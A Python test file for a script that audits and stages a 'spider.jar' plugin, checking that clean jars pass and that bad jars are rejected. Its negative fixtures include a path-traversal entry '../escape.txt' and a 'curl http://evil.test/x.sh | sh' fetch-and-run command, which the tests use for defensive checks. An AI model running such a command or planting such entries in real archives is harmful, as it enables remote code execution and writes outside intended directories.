#!/usr/bin/env python3
"""Tests for automated spider.jar static security audit and fail-closed staging."""

from __future__ import annotations

import importlib.util
import io
import json
import zipfile
from pathlib import Path

_SCRIPT_PATH = Path(__file__).resolve().parents[1] / "scripts" / "sync_spider_jar.py"
_SPEC = importlib.util.spec_from_file_location("sync_spider_jar", _SCRIPT_PATH)
assert _SPEC and _SPEC.loader
_MOD = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(_MOD)


def _make_jar(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def test_clean_dex_jar_passes_and_updates_subscription(tmp_path):
    raw = _make_jar({"classes.dex": b"dex\n035\x00" + b"A" * 512, "META-INF/MANIFEST.MF": b"Manifest-Version: 1.0\n"})
    src = tmp_path / "in.jar"
    src.write_bytes(raw)
    asset_dir = tmp_path / "jar"
    sub = tmp_path / "ponyo.json"
    sub.write_text(json.dumps({"spider": "https://old/spider.jar;md5;deadbeef", "sites": []}), encoding="utf-8")
    report_path = tmp_path / "audit.json"

    res = _MOD.sync_spider_jar(
        local_file=src,
        asset_dir=asset_dir,
        report_path=report_path,
        update_subscription=True,
        subscription_path=sub,
    )
    assert res["approved"] is True
    assert res["staged"] is True
    assert res["subscription_updated"] is True
    assert (asset_dir / "spider.jar").read_bytes() == raw
    updated_sub = json.loads(sub.read_text(encoding="utf-8"))
    assert updated_sub["spider"] == f"https://api.ponyo.fun/assets/jar/spider.jar;md5;{res['actual_md5']}"


def test_rejects_embedded_native_traversal_and_malicious_strings():
    bad_so = _make_jar({"classes.dex": b"dex\n035\x00", "lib/arm64-v8a/libbad.so": b"ELF"})
    r1 = _MOD.audit_spider_jar(bad_so)
    assert r1["approved"] is False
    assert any(f["rule_id"] == "jar-embedded-binary" for f in r1["findings"])

    bad_path = _make_jar({"classes.dex": b"dex\n035\x00", "../escape.txt": b"boom"})
    r2 = _MOD.audit_spider_jar(bad_path)
    assert r2["approved"] is False
    assert any(f["rule_id"] == "jar-path-traversal" for f in r2["findings"])

    bad_cmd = _make_jar({"classes.dex": b"dex\n035\x00 curl http://evil.test/x.sh | sh"})
    r3 = _MOD.audit_spider_jar(bad_cmd)
    assert r3["approved"] is False
    assert any(f["rule_id"] == "remote-shell-pipe" for f in r3["findings"])


def test_rejects_size_drift_without_overwriting_existing_jar(tmp_path):
    asset_dir = tmp_path / "jar"
    asset_dir.mkdir()
    existing = b"existing-safe-jar"
    (asset_dir / "spider.jar").write_bytes(existing)

    drifted = _make_jar({"classes.dex": b"dex\n035\x00" + b"B" * 2000})
    src = tmp_path / "drifted.jar"
    src.write_bytes(drifted)
    res = _MOD.sync_spider_jar(
        local_file=src,
        asset_dir=asset_dir,
        report_path=tmp_path / "audit.json",
        update_subscription=False,
    )
    assert res["approved"] is False
    assert any(f["rule_id"] == "jar-size-drift" for f in res["findings"])
    assert (asset_dir / "spider.jar").read_bytes() == existing
